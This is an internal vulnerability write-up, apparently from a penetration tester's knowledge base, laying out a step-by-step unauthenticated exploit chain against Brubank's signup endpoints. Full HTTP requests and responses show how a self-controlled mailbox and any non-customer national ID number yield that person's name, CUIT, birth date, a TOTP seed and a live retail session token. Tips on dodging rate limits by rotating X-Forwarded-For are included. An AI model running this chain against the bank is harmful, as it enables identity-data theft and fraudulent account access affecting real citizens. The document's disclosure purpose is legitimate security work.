# Brubank endpoint1：/signup 消费 ONBOARDING token → 匿名取 PII + 有效零售 sessionToken

> 同族端点：`/startup?email=`、`/startup/dni`、`/startup/recover/start`、`/login/request-token`、`/graphql`。
> 本条只讲**`/signup` 用 `token=` 参数消费 ONBOARDING token** 这一条，
> 与「`/signup` + `emailAddress=` 的 hasInvite 布尔 oracle」是同一个 URL 的不同参数路径，别混。

## 脆弱点一句话
`/startup/dni` 拿到的 `ONBOARDING` token 在 `POST /signup` 被消费时，服务端既不校验
**该 token 是否属于该邮箱**，也不校验**该 DNI 是否为本行客户**，直接返回该 DNI 对应的
身份 PII（姓名 / CUIT / 生日 / 性别）、该账户的 TOTP 密钥，并**下发一枚真实可用的零售 sessionToken**。

## 前置条件
1. `https://endpoint1.<domain>` 公网可达；**必须直连**：`curl --noproxy '*'`，Python `session.trust_env = False`
   （本机 fake-ip/企业代理会造出假 200，这是本类第一误报源）。
2. 一个可收信的自控邮箱（Guerrilla Mail / mail.tm，用 REST API 开新地址并轮询收件箱）。
3. 任意 8 位非客户 DNI（验证用 30000000；阿根廷绝大多数未注册公民的 DNI 都满足此条件）。
4. 无需账号、OTP、验证码、CSRF、attest 头。

## 完整链路

### 步骤 1 — 匿名铸一枚真实 confirm-email token
```http
POST /startup?email=<自控邮箱> HTTP/2
Host: endpoint1.<domain>
X-Forwarded-For: 203.0.113.77

```
```http
HTTP/2 200
content-length: 0
x-source: bb
```
自控收件箱收到（发件人 `info@brubank.com`）正文链接：
```
https://<domain>/app/startup/confirm-email/571180f2-82a3-435b-a93b-8befc291b468
```
取其中 UUID。**这一步本身是「任意收件人发信」**（见 kb `brubank-endpoint1-startup-unauth-arbitrary-recipient-email-d`），
价值在于攻击者自控邮箱时能把 token 读出来喂给下一步。

### 步骤 2 — 用该 token 换 ONBOARDING token（不校验 DNI 归属）
```http
POST /startup/dni?token=<步骤1 UUID> HTTP/2
Host: endpoint1.<domain>
Content-Type: application/x-www-form-urlencoded
X-Forwarded-For: 203.0.113.77

dni=30000000&canApplyOnboardingLite=true
```
```http
HTTP/2 200
{"next_step":"ONBOARDING","token":"9486de21-e5b4-4b21-b720-36fb9e522f5c"}
```
- `token` 必须在 **query**（form body 放 token 会 400）。
- `next_step=ONBOARDING` = 该 DNI 非客户（可开户）；`RECOVER` = 该 DNI 是真实客户（走找回链，见 kb 1062/1064）。

### 步骤 3 — 核心：`/signup` 消费 token，回吐 PII + TOTP 密钥 + sessionToken
```http
POST /signup HTTP/2
Host: endpoint1.<domain>
Content-Type: application/x-www-form-urlencoded

token=9486de21-e5b4-4b21-b720-36fb9e522f5c
```
```http
HTTP/2 200   content-length: 623
{"birthDate":{"Year":2000,"Month":10,"Day":21},
 "cuitCuil":"20300000003",
 "emailAddress":"<自控邮箱>",
 "firstName":"Senuhs",
 "hasInvite":true,
 "lastName":"Ssenuhss",
 "otp":"otpauth://totp/brubank:...secret=<REDACTED>",
 "phrase":"...",
 "sessionToken":"<REDACTED>",
 "sex":"MALE",
 "signUp":true}
```
关键点：
- `token` **必须在 form body**（放 query 无效，这是与步骤 2 相反的参数位置契约）。
- `token` 一次性：二次使用 → `400 {"code":44}`。
- `cuitCuil` 由 DNI 推导（`20` + DNI + `3`），可与输入 DNI 交叉验证返回的确是同一主体。
- `otp` 是该账户的 TOTP 注册 URI —— **TOTP 种子泄露**，后续若该号被真实使用可直接生成动态码。
- `sessionToken` 是 64 hex，**不是占位字段**（见步骤 4）。

### 步骤 4 — 证明 sessionToken 是真实可用会话
```http
POST /graphql HTTP/2
Host: endpoint1.<domain>
authorization: <64hex sessionToken>          ← 裸值，不带 Bearer
Content-Type: application/json

{"query":"{user{__typename}}"}
```
```http
HTTP/2 200
{"data":{"user":{"__typename":"User"}}}
```
```http
{"query":"{pullTransfer{__typename}}"}  →  200 {"data":{"pullTransfer":{"__typename":"PullTransferQueries"}}}
```
对照（同一请求）：
| 鉴权方式 | 结果 |
|---|---|
| 不带 `authorization` | `code21`（未认证） |
| `authorization: <64hex>`（裸值） | **200，data 有值** |
| `Authorization: Bearer <64hex>` | 403，空体 |

→ 裸 `authorization` 头可用、`Bearer` 前缀反而被拒，是该服务最容易踩错的一点。

## 判据速查
| 观察 | 含义 |
|---|---|
| `/startup/dni` → `next_step=ONBOARDING` | 该 DNI 非客户，可进入 `/signup` 消费 |
| `/signup` 200 且 body 含 `sessionToken` + `firstName`/`cuitCuil`/`birthDate` | **成立**：匿名取得 PII + 可用会话 |
| `/signup` 400 `code44` | token 已用/过期，或该 DNI 是客户（RECOVER token 不可在 /signup 用） |
| `/graphql` 裸 `authorization` 200 且 `data` 非空 | 会话真实有效（非装饰字段） |
| `/graphql` 带 `Bearer` → 403 空体 | 正常现象，改用裸值 |

## 失败/误判排查
| 现象 | 原因 |
|---|---|
| 400 `code13` / `code18` | `token` 放错位置：`/startup/dni` 的 token 在 **query**，`/signup` 的 token 在 **form body** |
| 400 `code44` | token 一次性已消费；或 DNI 走 RECOVER 分支（真实客户） |
| 200 但 body 非 JSON / 明显代理页 | 走了系统代理 → `--noproxy '*'` / `trust_env=False` |
| 1484B 左右拦截页 + `x-azure-ref` | Azure FD/WAF 拦截，不是接口不存在 |
| `/signup` 429 `code52` | 按**真实出口 IP** 限流（XFF 不生效，与 `/startup` 相反），换出口 IP 或等窗口 |
| `/startup/dni` 429 `code52` | 按 X-Forwarded-For + 收件邮箱记账，换 XFF 即可 |

## 影响与边界
- **成立**：无账号/OTP/验证码，仅凭自控邮箱 + 任意非客户 DNI，即可
  (a) 拉取该 DNI 对应的姓名/CUIT/生日/性别等身份 PII；
  (b) 取得该账户 TOTP 密钥（`otpauth://` 内含 secret）；
  (c) 取得一枚**真实可用**的零售 sessionToken 并鉴权 `/graphql`。
- **对真实客户**：RECOVER 分支 token 在 `/signup` 恒 400 `code44`，**不可跨客户挪用**；
  即该链不能直接接管已有客户会话，只能以未注册公民身份建档。
- **未验证**：只验证到 GraphQL 查询根可解析，未取余额/交易/联系人，不要夸大为资金操作或转账。
- **合规**：只做 1~2 个非客户 DNI 的定性证明，不要批量建号或对真实客户使用。

## 与其他条目的关系
- `/startup?email=` 发信链：kb `brubank-endpoint1-startup-unauth-arbitrary-recipient-email-d`
- `/startup/dni` 存在性 oracle + `/startup/recover/start`：kb `brubank-endpoint1-startup-dni-unauth-customer-existence-orac`
- 找回链下发 INCODE ACCESS JWT：kb `brubank-endpoint1-匿名找回下发-incode-访问-jwt-incode_session-流-找回`
- `/signup` + `emailAddress=` 的 hasInvite oracle：kb `brubank-endpoint1-signup-hasinvite-unauth-email-invite-oracl`
  （⚠ 该条目断言「/signup 只泄露两个布尔、不可升级」——**仅对 `emailAddress=` 参数成立**；
  换成 `token=` 参数即本条，可拿到 PII + sessionToken，升级结论需按参数区分）